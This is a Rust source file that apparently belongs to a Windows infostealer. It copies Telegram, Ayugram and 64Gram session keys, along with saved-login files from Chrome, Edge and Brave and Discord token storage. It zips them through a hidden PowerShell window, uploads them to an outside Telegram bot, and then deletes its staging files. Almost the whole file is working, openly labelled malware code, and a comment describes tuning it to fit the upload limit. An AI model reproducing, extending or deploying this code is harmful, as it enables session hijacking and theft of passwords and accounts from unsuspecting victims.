use reqwest::blocking::Client;
use std::process::Command;
use crate::telegram::{send_message, send_file};
use std::fs;
use std::path::Path;

// BUGFIX #10: was copying ALL tdata via robocopy /E — huge, hit TG 50MB limit.
//   now copies login-minimal: key_datas + D877F783D5D3EF8C{0,1,2...} only.
//   also added Ayugram + 64Gram paths.
pub fn steal_telegram(client: &Client) {
    send_message(client, "<b>Telegram Stealer</b>\n<pre>scanning tdata...</pre>");

    let appdata = match std::env::var("APPDATA") {
        Ok(v) => v,
        Err(_) => {
            return send_message(client, "<b>Error</b>\n<pre>APPDATA env missing</pre>");
        }
    };

    // (folder name under APPDATA, label for our staging)
    let targets = [
        ("Telegram Desktop", "tg"),
        ("Ayugram",          "ayu"),
        ("64Gram",           "ext"),
    ];

    let temp_dir = "C:\\Windows\\Temp\\tg_steal";
    let _ = fs::create_dir_all(temp_dir);
    let mut found_any = false;

    for (app_folder, label) in &targets {
        let tdata_path = format!("{}\\{}\\tdata", appdata, app_folder);
        if !Path::new(&tdata_path).exists() { continue; }
        found_any = true;

        let staging = format!("{}\\{}", temp_dir, label);
        let _ = fs::create_dir_all(&staging);

        // 1. copy root key_datas (main auth key, encrypted w/ local passcode or default)
        let root_key = format!("{}\\key_datas", tdata_path);
        if Path::new(&root_key).exists() {
            let _ = fs::copy(&root_key, format!("{}\\key_datas", staging));
        }

        // 2. copy all D877F783D5D3EF8C{,0,1,2,...} dirs (per-account keys + configs)
        if let Ok(entries) = fs::read_dir(&tdata_path) {
            for entry in entries.flatten() {
                let name = entry.file_name().to_string_lossy().to_string();
                if name.starts_with("D877F783D5D3EF8C") {
                    let src = entry.path();
                    let dst = format!("{}\\{}", staging, name);
                    // xcopy /E /I /Q /H /Y — quiet recursive, including hidden
                    let _ = Command::new("cmd.exe").args(&[
                        "/C", "xcopy", &src.to_string_lossy(), &dst,
                        "/E", "/I", "/Q", "/H", "/Y",
                    ]).output();
                }
            }
        }
        send_message(client, &format!("<b>Telegram Stealer</b>\n<pre>got {}</pre>", app_folder));
    }

    if !found_any {
        let _ = fs::remove_dir_all(temp_dir);
        return send_message(client, "<b>Error</b>\n<pre>none of Telegram/Ayugram/64Gram installed</pre>");
    }

    // zip via PowerShell
    let zip_path = "C:\\Windows\\Temp\\tdata.zip";
    let ps = format!(
        "Compress-Archive -Path '{}\\*' -DestinationPath '{}' -Force",
        temp_dir, zip_path
    );
    let _ = Command::new("powershell")
        .args(&["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps])
        .output();

    if Path::new(zip_path).exists() {
        let meta = fs::metadata(zip_path).map(|m| m.len()).unwrap_or(0);
        if meta > 50 * 1024 * 1024 {
            send_message(client, "<b>Warning</b>\n<pre>zip > 50MB, TG will reject. split later.</pre>");
        }
        send_message(client, "<b>Telegram Stealer</b>\n<pre>uploading tdata.zip...</pre>");
        send_file(client, zip_path);
        let _ = fs::remove_file(zip_path);
    } else {
        send_message(client, "<b>Error</b>\n<pre>zip failed</pre>");
    }
    let _ = fs::remove_dir_all(temp_dir);
}

// chrome/edge raw files. real password decryption is a separate module —
// needs DPAPI + AES-GCM v10 unwrap. for now: collect raw Login Data + Local State.
pub fn steal(client: &Client) {
    send_message(client, "<b>Stealer</b>\n<pre>collecting raw artifacts...</pre>");
    let temp_dir = "C:\\Windows\\Temp\\stolen_data";
    let _ = fs::create_dir_all(temp_dir);

    let paths: &[(&str, &str, &str)] = &[
        ("LOCALAPPDATA", "\\Google\\Chrome\\User Data\\Default\\Login Data",    "chrome_logins"),
        ("LOCALAPPDATA", "\\Google\\Chrome\\User Data\\Local State",            "chrome_state"),
        ("LOCALAPPDATA", "\\Microsoft\\Edge\\User Data\\Default\\Login Data",   "edge_logins"),
        ("LOCALAPPDATA", "\\Microsoft\\Edge\\User Data\\Local State",           "edge_state"),
        ("LOCALAPPDATA", "\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data", "brave_logins"),
        ("LOCALAPPDATA", "\\BraveSoftware\\Brave-Browser\\User Data\\Local State",         "brave_state"),
        ("APPDATA",      "\\discord\\Local Storage\\leveldb",                   "discord_leveldb"),
    ];

    for (env, path, name) in paths {
        if let Ok(base) = std::env::var(env) {
            let full = format!("{}{}", base, path);
            if let Ok(meta) = fs::metadata(&full) {
                if meta.is_file() {
                    let _ = fs::copy(&full, format!("{}\\{}", temp_dir, name));
                } else if meta.is_dir() {
                    let _ = Command::new("cmd").args(&[
                        "/C", "xcopy", &full, &format!("{}\\{}", temp_dir, name),
                        "/E", "/I", "/Q", "/Y",
                    ]).output();
                }
            }
        }
    }

    let zip_path = "C:\\Windows\\Temp\\stolen.zip";
    let ps = format!(
        "Compress-Archive -Path '{}\\*' -DestinationPath '{}' -Force",
        temp_dir, zip_path
    );
    let _ = Command::new("powershell")
        .args(&["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps])
        .output();

    if fs::metadata(zip_path).is_ok() {
        send_file(client, zip_path);
        let _ = fs::remove_file(zip_path);
    } else {
        send_message(client, "<b>Error</b>\n<pre>nothing collected or zip failed</pre>");
    }
    let _ = fs::remove_dir_all(temp_dir);
}